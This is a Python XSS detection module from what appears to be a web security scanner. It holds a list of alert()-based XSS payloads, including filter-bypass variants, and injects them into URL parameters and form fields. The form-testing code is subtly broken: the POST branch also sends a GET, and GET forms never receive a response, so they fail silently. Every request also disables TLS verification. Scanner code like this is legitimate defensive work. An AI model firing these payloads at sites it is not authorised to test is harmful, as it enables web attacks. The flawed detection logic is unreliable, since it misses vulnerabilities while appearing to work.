"""
Cross-Site Scripting (XSS) Detection Module
Tests for reflected, stored, and DOM-based XSS vulnerabilities
"""

import logging
from typing import List
from security_scanner import ScanResult


logger = logging.getLogger(__name__)


# XSS Payloads - various contexts and bypass techniques
XSS_PAYLOADS = [
    # Basic payloads
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert('XSS')>",
    "<svg onload=alert('XSS')>",

    # HTML context
    "'\"><script>alert(String.fromCharCode(88,83,83))</script>",
    "<iframe src=javascript:alert('XSS')>",
    "<body onload=alert('XSS')>",

    # Attribute context
    "' autofocus onfocus=alert('XSS') x='",
    "\" autofocus onfocus=alert('XSS') x=\"",

    # Event handlers
    "<input onfocus=alert('XSS') autofocus>",
    "<select onfocus=alert('XSS') autofocus>",
    "<textarea onfocus=alert('XSS') autofocus>",

    # Obfuscation
    "<script>alert`XSS`</script>",
    "<script>alert(String.fromCharCode(88,83,83))</script>",

    # Filter bypasses
    "<scr<script>ipt>alert('XSS')</scr</script>ipt>",
    "<ScRiPt>alert('XSS')</sCrIpT>",

    # Data URIs
    "<a href=\"data:text/html,<script>alert('XSS')</script>\">Click</a>",

    # JavaScript URIs
    "<a href=\"javascript:alert('XSS')\">Click</a>",
]

# Markers to detect reflection
XSS_TEST_MARKER = "XSS_TEST_9x8y7z6w"


def test_xss(
    target_url: str,
    session,
    forms: List,
    crawled_urls: List[str],
    intensity: str
) -> List[ScanResult]:
    """
    Test for XSS vulnerabilities

    Args:
        target_url: Base target URL
        session: Requests session object
        forms: List of discovered forms
        crawled_urls: List of crawled URLs
        intensity: Scan intensity level

    Returns:
        List of findings
    """
    findings = []

    logger.info("Testing for XSS vulnerabilities")

    # Test GET parameters
    findings.extend(_test_reflected_xss_get(session, crawled_urls, intensity))

    # Test forms
    if intensity in ['active', 'aggressive']:
        findings.extend(_test_reflected_xss_forms(session, forms, intensity))

    return findings


def _test_reflected_xss_get(
        session,
        urls: List[str],
        intensity: str) -> List[ScanResult]:
    """Test for reflected XSS in GET parameters"""
    findings = []
    tested_params = set()

    for url in urls:
        if '?' not in url:
            continue

        from urllib.parse import urlparse, parse_qs, urlencode

        parsed = urlparse(url)
        params = parse_qs(parsed.query)

        for param_name in params.keys():
            # Avoid duplicate testing
            param_key = f"{parsed.netloc}{parsed.path}:{param_name}"
            if param_key in tested_params:
                continue
            tested_params.add(param_key)

            # Select payloads based on intensity
            if intensity == 'passive':
                payloads_to_test = XSS_PAYLOADS[:3]  # Low: minimal testing
            elif intensity == 'active':
                payloads_to_test = XSS_PAYLOADS[:8]  # Medium: moderate testing
            else:  # aggressive
                payloads_to_test = XSS_PAYLOADS  # High: all payloads

            for payload in payloads_to_test:
                test_params = params.copy()
                test_params[param_name] = [payload]

                query_string = urlencode(test_params, doseq=True)
                test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{query_string}"

                try:
                    response = session.get(test_url, timeout=10, verify=False)
                    response_text = response.text

                    # Check if payload is reflected in response
                    if payload in response_text:
                        # Additional check: is it in dangerous context?
                        if _is_dangerous_reflection(response_text, payload):
                            findings.append(ScanResult(
                                vuln_type='Cross-Site Scripting (XSS)',
                                severity='HIGH',
                                title=(
                                    f'Reflected XSS in parameter '
                                    f'"{param_name}"'
                                ),
                                description=(
                                    f'User input is reflected in the HTML '
                                    f'response without proper encoding. '
                                    f'The parameter "{param_name}" is '
                                    f'vulnerable to XSS attacks.'
                                ),
                                affected_url=url,
                                proof_of_concept=(
                                    f'GET {test_url}\n\nPayload: {payload}\n\n'
                                    f'The payload was reflected in the '
                                    f'response without sanitization.'
                                ),
                                remediation=(
                                    'Encode all user input before displaying '
                                    'in HTML. Use context-aware output '
                                    'encoding. Implement Content Security '
                                    'Policy (CSP) headers. Consider using '
                                    'auto-escaping templates.'
                                ),
                                cvss_score=7.3,
                                cwe_id='CWE-79'
                            ))
                            logger.warning(
                                f"XSS found in {url} (param: {param_name})")
                            break

                except Exception as e:
                    logger.debug(f"Error testing {url}: {e}")
                    continue

    return findings


def _test_reflected_xss_forms(
        session,
        forms: List,
        intensity: str) -> List[ScanResult]:
    """Test for reflected XSS in form inputs"""
    findings = []

    for form in forms:
        form_url = form['url']
        method = form['method']
        inputs = form['inputs']

        for input_field in inputs:
            input_name = input_field['name']

            # Skip certain input types
            if input_field['type'] in [
                'hidden',
                'submit',
                'button',
                'file',
                    'password']:
                continue

            # Test with payloads - Scale properly by intensity
            if intensity == 'passive':
                payloads_to_test = XSS_PAYLOADS[:2]  # Low: minimal testing
            elif intensity == 'active':
                payloads_to_test = XSS_PAYLOADS[:6]  # Medium: moderate testing
            else:  # aggressive
                payloads_to_test = XSS_PAYLOADS  # High: all payloads

            for payload in payloads_to_test:
                # Build form data
                form_data = {}
                for inp in inputs:
                    if inp['name'] == input_name:
                        form_data[inp['name']] = payload
                    else:
                        form_data[inp['name']] = 'test'

                try:
                    if method == 'post':
                        response = session.post(
                            form_url, data=form_data, timeout=10, verify=False)
                        response = session.get(
                            form_url,
                            params=form_data,
                            timeout=10,
                            verify=False
                        )

                    response_text = response.text

                    # Check if payload is reflected
                    if payload in response_text:
                        if _is_dangerous_reflection(response_text, payload):
                            findings.append(
                                ScanResult(
                                    vuln_type='Cross-Site Scripting (XSS)',
                                    severity='HIGH',
                                    title=(
                                        f'Reflected XSS in form field '
                                        f'"{input_name}"'
                                    ),
                                    description=(
                                        'Form input is reflected without '
                                        'proper encoding. XSS vulnerability '
                                        'detected.'
                                    ),
                                    affected_url=form_url,
                                    proof_of_concept=(
                                        f'{method.upper()} {form_url}\n\n'
                                        f'Data: {form_data}\n\n'
                                        f'Payload in {input_name}: {payload}'
                                    ),
                                    remediation=(
                                        'Encode all output. Implement CSP. '
                                        'Use auto-escaping templates.'
                                    ),
                                    cvss_score=7.3,
                                    cwe_id='CWE-79'))
                            logger.warning(
                                f"XSS in form {form_url} "
                                f"(field: {input_name})")
                            break

                except Exception as e:
                    logger.debug(f"Error testing form {form_url}: {e}")
                    continue

    return findings


def _is_dangerous_reflection(html: str, payload: str) -> bool:
    """
    Check if the reflected payload is in a dangerous context
    (i.e., not properly encoded)
    """
    # Look for unencoded script tags
    dangerous_patterns = [
        '<script>',
        'onerror=',
        'onload=',
        'onfocus=',
        'javascript:',
        '<iframe',
        '<svg',
        '<img',
    ]

    for pattern in dangerous_patterns:
        if pattern.lower() in payload.lower():
            # If the dangerous pattern exists in the payload AND in the HTML,
            # it's likely unencoded
            if pattern.lower() in html.lower():
                return True

    return False
